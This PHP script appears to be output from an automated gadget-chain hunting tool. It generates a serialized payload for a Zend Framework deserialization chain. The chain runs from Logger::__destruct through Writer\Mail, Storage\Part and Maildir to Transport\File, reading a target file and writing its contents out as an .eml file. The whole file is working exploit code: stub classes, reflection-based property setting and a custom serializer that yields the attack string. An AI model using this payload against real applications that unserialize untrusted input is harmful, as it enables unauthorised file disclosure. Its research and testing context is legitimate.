<?php
/**
 * PHP deserialization-chain payload generator
 * project: zendframework  chain: fr-2
 * chain: Zend\Log\Logger::__destruct → Logger::__destruct -> Writer\Mail::shutdown -> implode(eventsToMail) -> Mail\Storage\Part::__toString -> Maildir::getRawContent -> fopen/fgets/stream_get_contents -> Transport\File → exh/tests/fr-2.sh
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fr-2.php > payload.ser
 */

namespace Zend\Log {
#[\AllowDynamicProperties]
class Logger {
    public $priorities;
    public $writers;
    public $processors;
    public $writerPlugins;
    public $processorPlugins;
}
}

namespace Zend\Log\Writer {
#[\AllowDynamicProperties]
class Mail {
    public $eventsToMail;
    public $mail;
    public $transport;
    public $numEntriesPerPriority;
    public $subjectPrependText;
    public $filterPlugins;
    public $formatterPlugins;
    public $filters;
    public $formatter;
    public $convertWriteErrorsToExceptions;
    public $errorsToExceptionsConversionLevel;
}
}

namespace Zend\Mail\Storage {
#[\AllowDynamicProperties]
class Part {
    public $headers;
    public $content;
    public $topLines;
    public $parts;
    public $countParts;
    public $iterationPos;
    public $mail;
    public $messageNum;
}

#[\AllowDynamicProperties]
class Maildir {
    public $messageClass;
    public $files;
    public $has;
    public $iterationPos;
    public $iterationMax;
}
}

namespace Zend\Mail {
#[\AllowDynamicProperties]
class Message {
    public $body;
    public $headers;
    public $encoding;
}
}

namespace Zend\Mail\Transport {
#[\AllowDynamicProperties]
class File {
    public $options;
    public $lastFile;
}

#[\AllowDynamicProperties]
class FileOptions {
    public $path;
    public $callback;
    public $__strictMode__;
}
}

namespace Zend\Json {
#[\AllowDynamicProperties]
class Expr {
    public $expression;
}
}

namespace Zend\Log\Formatter {
#[\AllowDynamicProperties]
class Simple {
    public $format;
    public $dateTimeFormat;
}
}

namespace Zend\Stdlib {
class SplPriorityQueue implements \Serializable {
    // Serializable stub: serialize() returns embedded data
    public function serialize(): string { return "a:0:{}"; }
    public function unserialize($data): void {}
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Zend\\Log\\Logger'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00priorities", "\x00*\x00writers", "\x00*\x00processors", "\x00*\x00writerPlugins", "\x00*\x00processorPlugins"];
setp($v1, "priorities", [0 => "EMERG", 1 => "ALERT", 2 => "CRIT", 3 => "ERR", 4 => "WARN", 5 => "NOTICE", 6 => "INFO", 7 => "DEBUG"]);
$v12 = (new \ReflectionClass('Zend\\Log\\Writer\\Mail'))->newInstanceWithoutConstructor();
$v12->__props = ["\x00*\x00eventsToMail", "\x00*\x00mail", "\x00*\x00transport", "\x00*\x00numEntriesPerPriority", "\x00*\x00subjectPrependText", "\x00*\x00filterPlugins", "\x00*\x00formatterPlugins", "\x00*\x00filters", "\x00*\x00formatter", "\x00*\x00convertWriteErrorsToExceptions", "\x00*\x00errorsToExceptionsConversionLevel"];
$v14 = (new \ReflectionClass('Zend\\Mail\\Storage\\Part'))->newInstanceWithoutConstructor();
$v14->__props = ["\x00*\x00headers", "\x00*\x00content", "\x00*\x00topLines", "\x00*\x00parts", "\x00*\x00countParts", "\x00*\x00iterationPos", "\x00*\x00mail", "\x00*\x00messageNum"];
setp($v14, "headers", null);
setp($v14, "content", null);
setp($v14, "topLines", "");
setp($v14, "parts", []);
setp($v14, "countParts", null);
setp($v14, "iterationPos", 1);
$v21 = (new \ReflectionClass('Zend\\Mail\\Storage\\Maildir'))->newInstanceWithoutConstructor();
$v21->__props = ["\x00*\x00messageClass", "\x00*\x00files", "\x00*\x00has", "\x00*\x00iterationPos", "\x00*\x00iterationMax"];
setp($v21, "messageClass", "\\Zend\\Mail\\Storage\\Message\\File");
setp($v21, "files", [0 => ["filename" => "/data/phpggc-hunt/projects/zendframework/exh/proof/fr-2-secret.txt"]]);
setp($v21, "has", ["uniqueid" => true, "delete" => false, "create" => false, "top" => false, "fetchPart" => true, "flags" => false]);
setp($v21, "iterationPos", 0);
setp($v21, "iterationMax", null);
setp($v14, "mail", $v21);
setp($v14, "messageNum", 1);
setp($v12, "eventsToMail", [0 => $v14]);
$v36 = (new \ReflectionClass('Zend\\Mail\\Message'))->newInstanceWithoutConstructor();
$v36->__props = ["\x00*\x00body", "\x00*\x00headers", "\x00*\x00encoding"];
setp($v36, "body", null);
setp($v36, "headers", null);
setp($v36, "encoding", "ASCII");
setp($v12, "mail", $v36);
$v40 = (new \ReflectionClass('Zend\\Mail\\Transport\\File'))->newInstanceWithoutConstructor();
$v40->__props = ["\x00*\x00options", "\x00*\x00lastFile"];
$v41 = (new \ReflectionClass('Zend\\Mail\\Transport\\FileOptions'))->newInstanceWithoutConstructor();
$v41->__props = ["\x00*\x00path", "\x00*\x00callback", "\x00*\x00__strictMode__"];
setp($v41, "path", "/data/phpggc-hunt/projects/zendframework/exh/proof");
$v44 = (new \ReflectionClass('Zend\\Json\\Expr'))->newInstanceWithoutConstructor();
$v44->__props = ["\x00*\x00expression"];
setp($v44, "expression", "fr-2-output.eml");
setp($v41, "callback", [0 => $v44, 1 => "__toString"]);
setp($v41, "__strictMode__", true);
setp($v40, "options", $v41);
setp($v40, "lastFile", null);
setp($v12, "transport", $v40);
setp($v12, "numEntriesPerPriority", []);
setp($v12, "subjectPrependText", null);
setp($v12, "filterPlugins", null);
setp($v12, "formatterPlugins", null);
setp($v12, "filters", []);
$v54 = (new \ReflectionClass('Zend\\Log\\Formatter\\Simple'))->newInstanceWithoutConstructor();
$v54->__props = ["\x00*\x00format", "\x00*\x00dateTimeFormat"];
setp($v54, "format", "%timestamp% %priorityName% (%priority%): %message% %extra%");
setp($v54, "dateTimeFormat", "c");
setp($v12, "formatter", $v54);
setp($v12, "convertWriteErrorsToExceptions", true);
setp($v12, "errorsToExceptionsConversionLevel", 2);
setp($v1, "writers", [0 => $v12]);
$v59 = new \Zend\Stdlib\SplPriorityQueue(); // Serializable stub, data embedded in class definition
setp($v1, "processors", $v59);
setp($v1, "writerPlugins", null);
setp($v1, "processorPlugins", null);

echo hunt_ws($v1);
}
